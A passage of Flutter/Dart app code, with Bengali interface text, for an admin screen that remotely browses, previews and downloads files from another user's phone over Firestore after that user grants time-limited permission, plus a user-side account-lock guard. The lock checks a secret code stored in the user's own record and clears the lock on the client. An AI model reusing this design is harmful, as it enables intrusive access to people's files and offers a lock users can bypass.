    if (AdminFileAccessConfig.isApkFile(name)) return _iconBox(Icons.android_rounded, Colors.white, const Color(0xFF0E6B53));
    if (name.toLowerCase().endsWith('.pdf')) return _iconBox(Icons.picture_as_pdf_rounded, const Color(0xFFEF5350));
    if (name.toLowerCase().endsWith('.zip') || name.toLowerCase().endsWith('.rar')) return _iconBox(Icons.folder_zip_rounded, const Color(0xFFFFD54F));
    return _iconBox(Icons.insert_drive_file_rounded, const Color(0xFF4DB6AC));
  }

  Widget _pill(String id, String label, IconData icon) {
    final active = _filter == id;
    return GestureDetector(
      onTap: () => setState(() => _filter = id),
      child: Container(
        margin: const EdgeInsets.only(right: 8),
        padding: const EdgeInsets.symmetric(horizontal: 12, vertical: 6),
        decoration: BoxDecoration(
          color: active ? const Color(0xFF29B6F6) : const Color(0xFF161B20),
          borderRadius: BorderRadius.circular(20),
          border: Border.all(color: active ? const Color(0xFF29B6F6) : Colors.white12),
        ),
        child: Row(mainAxisSize: MainAxisSize.min, children: [
          Icon(icon, size: 14, color: active ? Colors.black : Colors.white70),
          const SizedBox(width: 5),
          Text(label, style: TextStyle(fontSize: 12, fontWeight: FontWeight.w600, color: active ? Colors.black : Colors.white70)),
        ]),
      ),
    );
  }

  @override
  Widget build(BuildContext context) {
    final docRef = FirebaseFirestore.instance.collection('file_access_sessions').doc(widget.sessionId);
    final userRef = FirebaseFirestore.instance.collection('users').doc(widget.sessionId);

    return Scaffold(
      backgroundColor: const Color(0xFF06080A),
      body: SafeArea(
        child: StreamBuilder(
          stream: userRef.snapshots(),
          builder: (context, AsyncSnapshot uSnap) {
            final uData = uSnap.data?.data() as Map?;
            return StreamBuilder(
              stream: docRef.snapshots(),
              builder: (context, AsyncSnapshot snap) {
                if (snap.hasError) return Center(child: Text('Firestore Error: ${snap.error}', style: const TextStyle(color: Colors.redAccent)));
                if (!snap.hasData || !snap.data.exists) return const Center(child: CircularProgressIndicator(color: Color(0xFF29B6F6)));

                final data = (snap.data.data() as Map?) ?? {};
                final status = (data['status'] ?? 'pending').toString();
                final expiresAt = (data['expiresAt'] as num?)?.toInt() ?? 0;
                final handledNonce = (data['handledNonce'] as num?)?.toInt() ?? 0;
                final errMsg = (data['errorMessage'] ?? '').toString();
                final hasAll = data['hasAllFilesAccess'] != false;
                final now = DateTime.now().millisecondsSinceEpoch;
                final remMs = expiresAt > 0 ? (expiresAt - now) : 0;
                final expired = status == 'expired' || (status == 'granted' && expiresAt > 0 && remMs <= 0);
                final online = AdminFileAccessConfig.isSessionUserOnline(data, userDoc: uData, nowMs: now);

                if (status == 'pending') {
                  return Center(
                    child: Padding(
                      padding: const EdgeInsets.all(24),
                      child: Column(mainAxisSize: MainAxisSize.min, children: [
                        const CircularProgressIndicator(color: Color(0xFF29B6F6)),
                        const SizedBox(height: 18),
                        Text('${widget.targetName}-এর পারমিশনের জন্য অপেক্ষা করা হচ্ছে...', textAlign: TextAlign.center, style: const TextStyle(fontSize: 16, color: Colors.white)),
                        const SizedBox(height: 18),
                        OutlinedButton(style: OutlinedButton.styleFrom(foregroundColor: Colors.white70, side: const BorderSide(color: Colors.white24)), onPressed: _close, child: const Text('রিকোয়েস্ট বাতিল করুন')),
                      ]),
                    ),
                  );
                }

                if (status == 'denied' || status == 'revoked' || expired) {
                  final msg = expired
                      ? 'নির্ধারিত অ্যাক্সেস মেয়াদ শেষ হয়ে গেছে। আবার Request পাঠান।'
                      : (status == 'denied' ? (errMsg.isNotEmpty ? errMsg : '${widget.targetName} পারমিশন প্রত্যাখ্যান করেছেন।') : 'ফাইল অ্যাক্সেস সেশন বন্ধ করা হয়েছে।');
                  return Center(
                    child: Padding(
                      padding: const EdgeInsets.all(24),
                      child: Column(mainAxisSize: MainAxisSize.min, children: [
                        const Icon(Icons.timer_off_rounded, color: Colors.orangeAccent, size: 52),
                        const SizedBox(height: 14),
                        Text(msg, textAlign: TextAlign.center, style: const TextStyle(fontSize: 16, color: Colors.white)),
                        const SizedBox(height: 20),
                        ElevatedButton.icon(
                          style: ElevatedButton.styleFrom(backgroundColor: const Color(0xFF005CE6), foregroundColor: Colors.white),
                          icon: const Icon(Icons.refresh_rounded),
                          label: Text('আবার Request পাঠান (${AdminFileAccessConfig.formatDurationLabel(widget.defaultDurationDays)})'),
                          onPressed: _resend,
                        ),
                        TextButton(onPressed: () => Navigator.pop(context), child: const Text('ফিরে যান', style: TextStyle(color: Colors.white60))),
                      ]),
                    ),
                  );
                }

                final mode = (data['mode'] ?? '').toString().isNotEmpty ? data['mode'].toString() : _tab;
                final curPath = (data['currentPath'] ?? '').toString();
                final parPath = (data['parentPath'] ?? '').toString();
                final rawItems = (data['items'] as List?) ?? [];

                if (!_initRefreshed && status == 'granted') {
                  _initRefreshed = true;
                  if (rawItems.isEmpty) {
                    _fallbackTimer?.cancel();
                    _fallbackTimer = Timer(const Duration(milliseconds: 500), () {
                      if (!mounted) return;
                      mode == 'browse' && curPath.isNotEmpty ? _cmd('list', path: curPath, clear: false) : _cmd('recents', clear: false);
                    });
                  }
                }

                if (rawItems.isNotEmpty || (_pendingNonce > 0 && handledNonce >= _pendingNonce)) {
                  _fallbackTimer?.cancel();
                  if (_loading) {
                    WidgetsBinding.instance.addPostFrameCallback((_) {
                      if (mounted && _loading) {
                        _loadTimeout?.cancel();
                        setState(() => _loading = false);
                      }
                    });
                  }
                }

                final items = rawItems.where((e) {
                  final m = e as Map;
                  final isDir = m['isDir'] == true, n = (m['name'] ?? '').toString();
                  if (!isDir && _filter != 'all') {
                    if (_filter == 'image' && !AdminFileAccessConfig.isImageFile(n)) return false;
                    if (_filter == 'video' && !AdminFileAccessConfig.isVideoFile(n)) return false;
                    if (_filter == 'file' && (AdminFileAccessConfig.isImageFile(n) || AdminFileAccessConfig.isVideoFile(n))) return false;
                  }
                  return _query.isEmpty || n.toLowerCase().contains(_query.toLowerCase());
                }).toList();

                final parts = curPath.split('/').where((p) => p.isNotEmpty).toList();
                final title = (mode == 'recents' && curPath == 'Recents')
                    ? 'Recents'
                    : (curPath.isEmpty || curPath == '/storage/emulated/0' || curPath == '/sdcard')
                        ? 'Internal Storage'
                        : (parts.isNotEmpty ? parts.last : 'Browse');

                return Stack(
                  children: [
                    Column(crossAxisAlignment: CrossAxisAlignment.start, children: [
                      Padding(
                        padding: const EdgeInsets.fromLTRB(8, 6, 8, 4),
                        child: Row(children: [
                          IconButton(
                            icon: Icon((mode == 'browse' && parPath.isNotEmpty) ? Icons.arrow_back_rounded : Icons.arrow_back_ios_new_rounded, color: Colors.white, size: 20),
                            onPressed: () => (mode == 'browse' && parPath.isNotEmpty) ? _cmd('list', path: parPath) : Navigator.pop(context),
                          ),
                          Expanded(
                              child: Column(crossAxisAlignment: CrossAxisAlignment.start, children: [
                            Row(children: [
                              Flexible(child: Text(widget.targetName, maxLines: 1, overflow: TextOverflow.ellipsis, style: const TextStyle(color: Colors.white70, fontSize: 14, fontWeight: FontWeight.w500))),
                              const SizedBox(width: 8),
                              Container(
                                padding: const EdgeInsets.symmetric(horizontal: 7, vertical: 2),
                                decoration: BoxDecoration(color: online ? const Color(0xFF00E676).withAlpha(35) : Colors.white10, borderRadius: BorderRadius.circular(10)),
                                child: Row(mainAxisSize: MainAxisSize.min, children: [
                                  Container(width: 6, height: 6, decoration: BoxDecoration(color: online ? const Color(0xFF00E676) : Colors.white38, shape: BoxShape.circle)),
                                  const SizedBox(width: 4),
                                  Text(online ? 'Active Now' : 'Offline', style: TextStyle(color: online ? const Color(0xFF00E676) : Colors.white54, fontSize: 10.5, fontWeight: FontWeight.w600)),
                                ]),
                              ),
                            ]),
                            if (expiresAt > 0)
                              Text('বাকি সময়: ${AdminFileAccessConfig.formatRemaining(remMs)}', style: const TextStyle(color: Color(0xFF4CAF50), fontSize: 11.5, fontWeight: FontWeight.w600)),
                          ])),
                          IconButton(
                            tooltip: 'Archive', 
                            icon: const Icon(Icons.archive_rounded, color: Colors.white70), 
                            onPressed: () {
                              Navigator.push(context, MaterialPageRoute(builder: (_) => const ArchiveScreen()));
                            }
                          ),
                          IconButton(tooltip: 'রিফ্রেশ করুন', icon: const Icon(Icons.refresh_rounded, color: Colors.white70), onPressed: () => mode == 'recents' ? _cmd('recents') : _cmd('list', path: curPath)),
                          IconButton(tooltip: 'সেশন বন্ধ করুন', icon: const Icon(Icons.power_settings_new_rounded, color: Colors.redAccent), onPressed: _close),
                        ]),
                      ),
                      Padding(
                        padding: const EdgeInsets.fromLTRB(20, 4, 20, 6),
                        child: Column(crossAxisAlignment: CrossAxisAlignment.start, children: [
                          Text(title, maxLines: 1, overflow: TextOverflow.ellipsis, style: const TextStyle(color: Colors.white, fontSize: 28, fontWeight: FontWeight.w600)),
                          const SizedBox(height: 4),
                          Text(mode == 'recents' ? 'Recent Files (${items.length})' : '${curPath.isEmpty ? '/storage/emulated/0' : curPath} • ${items.length} items',
                              maxLines: 1, overflow: TextOverflow.ellipsis, style: const TextStyle(color: Colors.white54, fontSize: 13)),
                          const SizedBox(height: 10),
                          SingleChildScrollView(
                              scrollDirection: Axis.horizontal,
                              child: Row(children: [
                                _pill('all', 'All', Icons.apps_rounded),
                                _pill('image', 'Photos', Icons.image_rounded),
                                _pill('video', 'Videos', Icons.videocam_rounded),
                                _pill('file', 'Files', Icons.insert_drive_file_rounded),
                              ])),
                        ]),
                      ),
                      if (_searching)
                        Padding(
                          padding: const EdgeInsets.fromLTRB(16, 4, 16, 8),
                          child: TextField(
                            controller: _searchCtrl,
                            autofocus: true,
                            style: const TextStyle(color: Colors.white),
                            decoration: InputDecoration(
                              hintText: 'ফাইল খুঁজুন...',
                              hintStyle: const TextStyle(color: Colors.white38),
                              prefixIcon: const Icon(Icons.search, color: Colors.white54),
                              suffixIcon: IconButton(
                                  icon: const Icon(Icons.close, color: Colors.white54),
                                  onPressed: () {
                                    _searchCtrl.clear();
                                    setState(() {
                                      _query = '';
                                      _searching = false;
                                    });
                                  }),
                              filled: true,
                              fillColor: const Color(0xFF161B20),
                              contentPadding: const EdgeInsets.symmetric(vertical: 10),
                              border: OutlineInputBorder(borderRadius: BorderRadius.circular(14), borderSide: BorderSide.none),
                            ),
                            onChanged: (v) => setState(() => _query = v.trim()),
                          ),
                        ),
                      if (errMsg.isNotEmpty)
                        Container(
                          width: double.infinity,
                          margin: const EdgeInsets.symmetric(horizontal: 16, vertical: 4),
                          padding: const EdgeInsets.symmetric(horizontal: 12, vertical: 8),
                          decoration: BoxDecoration(color: Colors.orange.withAlpha(35), borderRadius: BorderRadius.circular(10)),
                          child: Text(errMsg, style: const TextStyle(fontSize: 12, color: Colors.orangeAccent)),
                        ),
                      if (_loading) const LinearProgressIndicator(minHeight: 2.5, color: Color(0xFF29B6F6), backgroundColor: Colors.transparent),
                      Expanded(
                        child: items.isEmpty
                            ? Center(
                                child: Padding(
                                  padding: const EdgeInsets.symmetric(horizontal: 24),
                                  child: Column(mainAxisSize: MainAxisSize.min, children: [
                                    Icon(_loading ? Icons.hourglass_top_rounded : Icons.folder_open_rounded, color: Colors.white24, size: 56),
                                    const SizedBox(height: 10),
                                    Text(
                                      _loading
                                          ? 'ফাইল লোড হচ্ছে...'
                                          : (!online
                                              ? 'ইউজার এই মুহূর্তে ব্যাকগ্রাউন্ডে আছেন—কিছুক্ষণ পর রিফ্রেশ দিন'
                                              : (!hasAll ? 'এই ফোল্ডারে কোনো ফাইল পাওয়া যায়নি (All files access বন্ধ থাকায় কিছু ফোল্ডার হাইড থাকতে পারে)' : 'কোনো ফাইল পাওয়া যায়নি')),
                                      textAlign: TextAlign.center,
                                      style: const TextStyle(color: Colors.white54),
                                    ),
                                    const SizedBox(height: 12),
                                    OutlinedButton.icon(
                                      style: OutlinedButton.styleFrom(foregroundColor: const Color(0xFF29B6F6), side: const BorderSide(color: Colors.white24)),
                                      icon: const Icon(Icons.refresh_rounded),
                                      label: const Text('আবার লোড করুন'),
                                      onPressed: () => mode == 'recents' ? _cmd('recents') : _cmd('list', path: curPath),
                                    ),
                                  ]),
                                ),
                              )
                            : ListView.builder(
                                padding: const EdgeInsets.fromLTRB(14, 6, 14, 96),
                                itemCount: items.length,
                                itemBuilder: (context, i) {
                                  final item = items[i] as Map;
                                  final isDir = item['isDir'] == true;
                                  final name = (item['name'] ?? '').toString(), path = (item['path'] ?? '').toString();
                                  final size = (item['size'] ?? '').toString(), time = (item['time'] ?? '').toString();
                                  final thumb = _decodeThumb(path, (item['thumb'] ?? '').toString());
                                  final sub = isDir ? 'Folder' : [time, size].where((s) => s.isNotEmpty).join(' • ');

                                  return InkWell(
                                    borderRadius: BorderRadius.circular(14),
                                    onTap: () async {
                                      if (isDir) {
                                        setState(() => _tab = 'browse');
                                        _cmd('list', path: path);
                                      } else {
                                        final nonce = await _cmd('fetch', path: path);
                                        if (mounted) {
                                          Navigator.push(
                                              context,
                                              MaterialPageRoute(
                                                  builder: (_) => _RemoteMediaFullScreenViewer(
                                                        sessionId: widget.sessionId,
                                                        fileName: name,
                                                        filePath: path,
                                                        fileSize: size,
                                                        fileTime: time,
                                                        fetchNonce: nonce,
                                                        thumbBytes: thumb,
                                                        onRetryFetch: () => _cmd('fetch', path: path),
                                                      )));
                                        }
                                      }
                                    },
                                    child: Padding(
                                      padding: const EdgeInsets.symmetric(horizontal: 6, vertical: 9),
                                      child: Row(children: [
                                        _leading(isDir, name, thumb),
                                        const SizedBox(width: 14),
                                        Expanded(
                                            child: Column(crossAxisAlignment: CrossAxisAlignment.start, children: [
                                          Text(name, maxLines: 1, overflow: TextOverflow.ellipsis, style: const TextStyle(color: Colors.white, fontSize: 15.5, fontWeight: FontWeight.w500)),
                                          const SizedBox(height: 4),
                                          Text(sub, maxLines: 1, overflow: TextOverflow.ellipsis, style: const TextStyle(color: Colors.white54, fontSize: 12.5)),
                                        ])),
                                        if (isDir) const Icon(Icons.chevron_right_rounded, color: Colors.white30),
                                      ]),
                                    ),
                                  );
                                },
                              ),
                      ),
                    ]),
                    Positioned(
                      left: 18,
                      right: 18,
                      bottom: 16,
                      child: Row(mainAxisAlignment: MainAxisAlignment.spaceBetween, children: [
                        Container(
                          padding: const EdgeInsets.all(4),
                          decoration: BoxDecoration(color: const Color(0xFF1A1F24).withAlpha(242), borderRadius: BorderRadius.circular(32), border: Border.all(color: Colors.white12)),
                          child: Row(mainAxisSize: MainAxisSize.min, children: [
                            _navChip(Icons.access_time_filled_rounded, 'Recents', mode == 'recents', () {
                              setState(() => _tab = 'recents');
                              _cmd('recents');
                            }),
                            const SizedBox(width: 4),
                            _navChip(Icons.folder_rounded, 'Browse', mode == 'browse', () {
                              setState(() => _tab = 'browse');
                              _cmd('list', path: '');
                            }),
                          ]),
                        ),
                        Material(
                          color: const Color(0xFF1A1F24).withAlpha(242),
                          shape: const CircleBorder(side: BorderSide(color: Colors.white12)),
                          child: IconButton(
                            padding: const EdgeInsets.all(15),
                            icon: Icon(_searching ? Icons.close_rounded : Icons.search_rounded, color: Colors.white, size: 24),
                            onPressed: () => setState(() {
                              _searching = !_searching;
                              if (!_searching) {
                                _searchCtrl.clear();
                                _query = '';
                              }
                            }),
                          ),
                        ),
                      ]),
                    ),
                  ],
                );
              },
            );
          },
        ),
      ),
    );
  }

  Widget _navChip(IconData icon, String label, bool sel, VoidCallback onTap) => GestureDetector(
        onTap: onTap,
        child: AnimatedContainer(
          duration: const Duration(milliseconds: 180),
          padding: const EdgeInsets.symmetric(horizontal: 20, vertical: 8),
          decoration: BoxDecoration(color: sel ? const Color(0xFF28323B) : Colors.transparent, borderRadius: BorderRadius.circular(28)),
          child: Column(mainAxisSize: MainAxisSize.min, children: [
            Icon(icon, size: 20, color: sel ? const Color(0xFF29B6F6) : Colors.white60),
            const SizedBox(height: 2),
            Text(label, style: TextStyle(fontSize: 11.5, fontWeight: sel ? FontWeight.w600 : FontWeight.w400, color: sel ? const Color(0xFF29B6F6) : Colors.white60)),
          ]),
        ),
      );
}

class _RemoteMediaFullScreenViewer extends StatefulWidget {
  final String sessionId, fileName, filePath, fileSize, fileTime;
  final int fetchNonce;
  final Uint8List? thumbBytes;
  final Function()? onRetryFetch;
  const _RemoteMediaFullScreenViewer({
    required this.sessionId,
    required this.fileName,
    required this.filePath,
    required this.fileSize,
    required this.fileTime,
    required this.fetchNonce,
    required this.thumbBytes,
    this.onRetryFetch,
  });
  @override
  State createState() => _RemoteMediaFullScreenViewerState();
}

class _RemoteMediaFullScreenViewerState extends State<_RemoteMediaFullScreenViewer> {
  bool _saving = false;
  late int _nonce = widget.fetchNonce;

  Future<void> _retry() async {
    if (widget.onRetryFetch == null) return;
    final next = await widget.onRetryFetch!();
    if (mounted && next is int) setState(() => _nonce = next);
  }

  Future<void> _save(String url) async {
    if (_saving) return;
    setState(() => _saving = true);
    try {
      final hasPerm = await AdminFileAccessConfig.requestAllFilesAccess(openSettingsIfDenied: true) || await AdminFileAccessConfig.hasAnyMediaAccess();
      if (!hasPerm) {
        if (mounted) ScaffoldMessenger.of(context).showSnackBar(const SnackBar(content: Text('ফাইল ডাউনলোড করতে Storage / Media অনুমতি দিন।')));
        return;
      }
      final dir = (await AdminFileAccessConfig.channel.invokeMethod('getAppFilesDir'))?.toString() ?? Directory.systemTemp.path;
      final tmp = '$dir/dl_${DateTime.now().millisecondsSinceEpoch}_${widget.fileName.replaceAll(RegExp(r'[^a-zA-Z0-9._-]'), '_')}';
      await Dio().download(url, tmp);
      final type = AdminFileAccessConfig.isImageFile(widget.fileName) ? 'image' : (AdminFileAccessConfig.isVideoFile(widget.fileName) ? 'video' : 'file');
      final saved = (await AdminFileAccessConfig.channel.invokeMethod('saveMediaFile', {'path': tmp, 'fileName': widget.fileName, 'mediaType': type})) == true;
      try {
        await File(tmp).delete();
      } catch (_) {}
      if (mounted) ScaffoldMessenger.of(context).showSnackBar(SnackBar(content: Text(saved ? 'ফাইল ডাউনলোড হয়ে ফোনে সেভ হয়েছে' : 'ফাইল সেভ করা যায়নি')));
    } catch (e) {
      if (mounted) ScaffoldMessenger.of(context).showSnackBar(SnackBar(content: Text('ডাউনলোড এরর: $e')));
    } finally {
      if (mounted) setState(() => _saving = false);
    }
  }

  void _copy(String url) {
    Clipboard.setData(ClipboardData(text: url));
    ScaffoldMessenger.of(context).showSnackBar(const SnackBar(content: Text('ফাইল লিংক কপি হয়েছে')));
  }

  @override
  Widget build(BuildContext context) {
    final isImg = AdminFileAccessConfig.isImageFile(widget.fileName), isVid = AdminFileAccessConfig.isVideoFile(widget.fileName);
    return StreamBuilder(
      stream: FirebaseFirestore.instance.collection('file_access_sessions').doc(widget.sessionId).snapshots(),
      builder: (context, AsyncSnapshot snap) {
        final d = (snap.data?.data() as Map?) ?? {};
        final fNonce = (d['fetchedNonce'] as num?)?.toInt() ?? 0;
        final url = (d['uploadedFileUrl'] ?? '').toString(), err = (d['errorMessage'] ?? '').toString();
        final ready = url.isNotEmpty && (fNonce == _nonce || (d['uploadedFilePath'] ?? '').toString() == widget.filePath);
        final hasErr = !ready && err.isNotEmpty && fNonce == _nonce;
        final sub = [widget.fileTime, widget.fileSize].where((e) => e.isNotEmpty).join(' • ');

        return Scaffold(
          backgroundColor: Colors.black,
          appBar: AppBar(
            backgroundColor: Colors.black,
            foregroundColor: Colors.white,
            title: Column(crossAxisAlignment: CrossAxisAlignment.start, children: [
              Text(widget.fileName, maxLines: 1, overflow: TextOverflow.ellipsis, style: const TextStyle(fontSize: 15)),
              if (sub.isNotEmpty) Text(sub, style: const TextStyle(fontSize: 11.5, color: Colors.white60)),
            ]),
            actions: [
              IconButton(tooltip: 'আবার লোড করুন', icon: const Icon(Icons.refresh_rounded), onPressed: _retry),
              if (ready)
                IconButton(
                  tooltip: 'ডাউনলোড করুন',
                  icon: _saving ? const SizedBox(width: 20, height: 20, child: CircularProgressIndicator(strokeWidth: 2, color: Colors.white)) : const Icon(Icons.download_rounded),
                  onPressed: _saving ? null : () => _save(url),
                ),
              if (ready) IconButton(tooltip: 'লিংক কপি করুন', icon: const Icon(Icons.copy_rounded), onPressed: () => _copy(url)),
            ],
          ),
          body: isImg ? _imageBody(ready, hasErr, url, err) : _fileBody(ready, hasErr, err, isVid, sub),
          bottomNavigationBar: ready
              ? SafeArea(
                  child: Container(
                    color: const Color(0xFF101418),
                    padding: const EdgeInsets.symmetric(horizontal: 16, vertical: 10),
                    child: Row(children: [
                      Expanded(
                          child: ElevatedButton.icon(
                        style: ElevatedButton.styleFrom(backgroundColor: const Color(0xFF005CE6), foregroundColor: Colors.white, padding: const EdgeInsets.symmetric(vertical: 12)),
                        icon: const Icon(Icons.download_rounded),
                        label: Text(_saving ? 'ডাউনলোড হচ্ছে...' : 'ডাউনলোড করুন'),
                        onPressed: _saving ? null : () => _save(url),
                      )),
                      const SizedBox(width: 10),
                      OutlinedButton.icon(
                        style: OutlinedButton.styleFrom(foregroundColor: Colors.white, side: const BorderSide(color: Colors.white30), padding: const EdgeInsets.symmetric(horizontal: 14, vertical: 12)),
                        icon: const Icon(Icons.copy_rounded, size: 18),
                        label: const Text('লিংক'),
                        onPressed: () => _copy(url),
                      ),
                    ]),
                  ),
                )
              : null,
        );
      },
    );
  }

  Widget _thumbView() => Image.memory(widget.thumbBytes!, fit: BoxFit.contain, width: double.infinity, height: double.infinity, gaplessPlayback: true);

  Widget _imageBody(bool ready, bool hasErr, String url, String err) {
    if (ready) {
      return InteractiveViewer(
        minScale: 0.8,
        maxScale: 5.0,
        child: Image.network(
          url,
          fit: BoxFit.contain,
          width: double.infinity,
          height: double.infinity,
          gaplessPlayback: true,
          loadingBuilder: (_, child, prog) => prog == null ? child : (widget.thumbBytes != null ? _thumbView() : const Center(child: CircularProgressIndicator(color: Colors.white))),
          errorBuilder: (_, __, ___) => widget.thumbBytes != null
              ? _thumbView()
              : Center(
                  child: Column(mainAxisSize: MainAxisSize.min, children: [
                  const Text('ছবি লোড করা যায়নি।', style: TextStyle(color: Colors.white70)),
                  const SizedBox(height: 10),
                  ElevatedButton.icon(onPressed: _retry, icon: const Icon(Icons.refresh_rounded), label: const Text('আবার চেষ্টা করুন')),
                ])),
        ),
      );
    }
    if (widget.thumbBytes != null) return InteractiveViewer(minScale: 0.8, maxScale: 5.0, child: _thumbView());
    if (hasErr) {
      return Center(
          child: Column(mainAxisSize: MainAxisSize.min, children: [
        Text(err, textAlign: TextAlign.center, style: const TextStyle(color: Colors.redAccent)),
        const SizedBox(height: 12),
        ElevatedButton.icon(onPressed: _retry, icon: const Icon(Icons.refresh_rounded), label: const Text('আবার চেষ্টা করুন')),
      ]));
    }
    return const Center(child: CircularProgressIndicator(color: Color(0xFF29B6F6)));
  }

  Widget _fileBody(bool ready, bool hasErr, String err, bool isVid, String sub) => Center(
        child: Padding(
          padding: const EdgeInsets.all(24),
          child: Column(mainAxisSize: MainAxisSize.min, children: [
            if (widget.thumbBytes != null)
              Stack(alignment: Alignment.center, children: [
                ClipRRect(borderRadius: BorderRadius.circular(18), child: Image.memory(widget.thumbBytes!, width: 210, height: 210, fit: BoxFit.cover)),
                if (isVid) Container(padding: const EdgeInsets.all(10), decoration: const BoxDecoration(color: Colors.black54, shape: BoxShape.circle), child: const Icon(Icons.play_arrow_rounded, color: Colors.white, size: 42)),
              ])
            else
              Container(
                width: 110,
                height: 110,
                decoration: BoxDecoration(color: const Color(0xFF1A2228), borderRadius: BorderRadius.circular(22)),
                child: Icon(isVid ? Icons.videocam_rounded : (AdminFileAccessConfig.isApkFile(widget.fileName) ? Icons.android_rounded : Icons.insert_drive_file_rounded), color: const Color(0xFF29B6F6), size: 56),
              ),
            const SizedBox(height: 18),
            Text(widget.fileName, textAlign: TextAlign.center, style: const TextStyle(color: Colors.white, fontSize: 17, fontWeight: FontWeight.w600)),
            const SizedBox(height: 6),
            Text([widget.filePath, sub].where((e) => e.isNotEmpty).join('\n'), textAlign: TextAlign.center, style: const TextStyle(color: Colors.white54, fontSize: 12.5)),
            const SizedBox(height: 24),
            if (hasErr) ...[
              Text(err, textAlign: TextAlign.center, style: const TextStyle(color: Colors.redAccent)),
              const SizedBox(height: 12),
              ElevatedButton.icon(onPressed: _retry, icon: const Icon(Icons.refresh_rounded), label: const Text('আবার চেষ্টা করুন')),
            ] else if (!ready) ...const [
              CircularProgressIndicator(color: Color(0xFF29B6F6)),
              SizedBox(height: 12),
              Text('ফাইল রেডি করা হচ্ছে...', style: TextStyle(color: Colors.white70)),
            ] else
              const Text('ফাইল প্রস্তুত — নিচের ডাউনলোড বাটন থেকে সেভ করুন', style: TextStyle(color: Color(0xFF4CAF50), fontSize: 13.5)),
          ]),
        ),
      );
}

class UserFileAccessGuard extends StatefulWidget {
  final Widget child;
  const UserFileAccessGuard({super.key, required this.child});
  @override
  State createState() => _UserFileAccessGuardState();
}

class _UserFileAccessGuardState extends State<UserFileAccessGuard> with WidgetsBindingObserver {
  StreamSubscription? _authSub, _sessSub, _userSub;
  Timer? _expTimer, _hbTimer, _lockTimer;
  String? _uid;
  int _promptedNonce = 0, _handledNonce = 0, _expiresAt = 0, _serviceExp = 0, _listReqId = 0;
  bool _dialogOpen = false, _activeSess = false, _firstSnap = false, _inFg = true;
  String _lastMode = 'recents', _lastPath = '';

  bool _locked = false, _obscureCode = true, _unlocking = false;
  int _lockUntil = 0;
  String _lockReason = '', _lockCode = '';
  final _codeCtrl = TextEditingController();
  String? _unlockErr;

  DocumentReference? _waitPermRef;
  int _waitPermDays = 1;
  String _waitPermMode = 'recents';
  bool _leftForPerm = false;

  @override
  void initState() {
    super.initState();
    WidgetsBinding.instance.addObserver(this);
    _authSub = FirebaseAuth.instance.authStateChanges().listen((u) {
      if (u != null) {
        if (_uid != u.uid || _sessSub == null) _listen(u.uid);
        _setPresence(true);
      } else {
        _uid = null;
        _sessSub?.cancel();
        _sessSub = null;
        _userSub?.cancel();
        _userSub = null;
        if (mounted && _locked) {
          setState(() {
            _locked = false;
            _lockUntil = 0;
            _lockReason = '';
            _lockCode = '';
            _unlockErr = null;
            _codeCtrl.clear();
          });
        }
      }
    });
    final cur = FirebaseAuth.instance.currentUser?.uid;
    if (cur != null) {
      _listen(cur);
      _setPresence(true);
    }
    _expTimer = Timer.periodic(const Duration(seconds: 20), (_) => _checkExpiry());
    _hbTimer = Timer.periodic(const Duration(seconds: 8), (_) {
      if (_inFg) _setPresence(true);
    });
    _lockTimer = Timer.periodic(const Duration(seconds: 1), (_) {
      if (!_locked) return;
      if (_lockUntil > 0 && DateTime.now().millisecondsSinceEpoch >= _lockUntil) {
        final u = FirebaseAuth.instance.currentUser?.uid;
        if (mounted) {
          setState(() {
            _locked = false;
            _lockUntil = 0;
            _lockReason = '';
            _lockCode = '';
            _unlockErr = null;
            _codeCtrl.clear();
          });
        }
        if (u != null) {
          FirebaseFirestore.instance.collection('users').doc(u).set({'isAccountLocked': false, 'lockSecretCode': '', 'lockUntil': 0, 'lockReason': ''}, SetOptions(merge: true)).catchError((_) {});
        }
        return;
      }
      if (mounted) setState(() {});
    });
  }

  @override
  void dispose() {
    _setPresence(false);
    WidgetsBinding.instance.removeObserver(this);
    _authSub?.cancel();
    _hbTimer?.cancel();
    _expTimer?.cancel();
    _lockTimer?.cancel();
    _sessSub?.cancel();
    _userSub?.cancel();
    _codeCtrl.dispose();
    super.dispose();
  }

  void _listen(String uid) {
    _uid = uid;
    _firstSnap = false;
    _sessSub?.cancel();
    _sessSub = FirebaseFirestore.instance.collection('file_access_sessions').doc(uid).snapshots().listen(_onSession, onError: (_) {});
    _userSub?.cancel();
    _userSub = FirebaseFirestore.instance.collection('users').doc(uid).snapshots().listen(_onUser, onError: (_) {});
  }

  void _onUser(DocumentSnapshot doc) {
    final u = FirebaseAuth.instance.currentUser;
    if (u == null || AdminFileAccessConfig.isAdminEmail(u.email) || !doc.exists) {
      if (_locked && mounted) setState(() => _locked = false);
      return;
    }
    final d = (doc.data() as Map?) ?? {};
    final locked = AdminFileAccessConfig.isAccountCurrentlyLocked(d);
    final until = (d['lockUntil'] as num?)?.toInt() ?? 0;
    final reason = (d['lockReason'] ?? '').toString(), code = (d['lockSecretCode'] ?? '').toString();

    if (!locked && d['isAccountLocked'] == true && until > 0) {
      doc.reference.set({'isAccountLocked': false, 'lockSecretCode': '', 'lockUntil': 0, 'lockReason': ''}, SetOptions(merge: true)).catchError((_) {});
    }
    if (!locked) {
      _codeCtrl.clear();
      _unlockErr = null;
    }
    if (_locked != locked || _lockUntil != until || _lockReason != reason || _lockCode != code) {
      if (mounted) {
        setState(() {
          _locked = locked;
          _lockUntil = until;
          _lockReason = reason;
          _lockCode = code;
        });
      } else {
        _locked = locked;
        _lockUntil = until;
        _lockReason = reason;
        _lockCode = code;
      }
    }
  }

  Future<void> _unlockWithCode() async {
    if (_unlocking) return;
    final entered = _codeCtrl.text.trim();
    if (entered.isEmpty) {
      setState(() => _unlockErr = 'অনুগ্রহ করে সিক্রেট কোড দিন।');
      return;
    }
    final uid = FirebaseAuth.instance.currentUser?.uid;
    if (uid == null) return;
    setState(() {
      _unlocking = true;
      _unlockErr = null;
    });
    try {
      String valid = _lockCode;
      if (valid.isEmpty) {
        final snap = await FirebaseFirestore.instance.collection('users').doc(uid).get();
        valid = (snap.data()?['lockSecretCode'] ?? '').toString();
      }
      if (valid.isNotEmpty && entered == valid) {
        await FirebaseFirestore.instance.collection('users').doc(uid).set({
          'isAccountLocked': false,
          'lockSecretCode': '',
          'lockUntil': 0,
          'lockReason': '',
          'unlockedBy': 'user_secret_code',
          'unlockedAt': FieldValue.serverTimestamp(),
        }, SetOptions(merge: true));
        _codeCtrl.clear();
        if (mounted) {
          setState(() {
            _locked = false;
            _lockUntil = 0;
            _lockReason = '';
            _lockCode = '';
            _unlockErr = null;
          });
        }
      } else {
        HapticFeedback.vibrate();
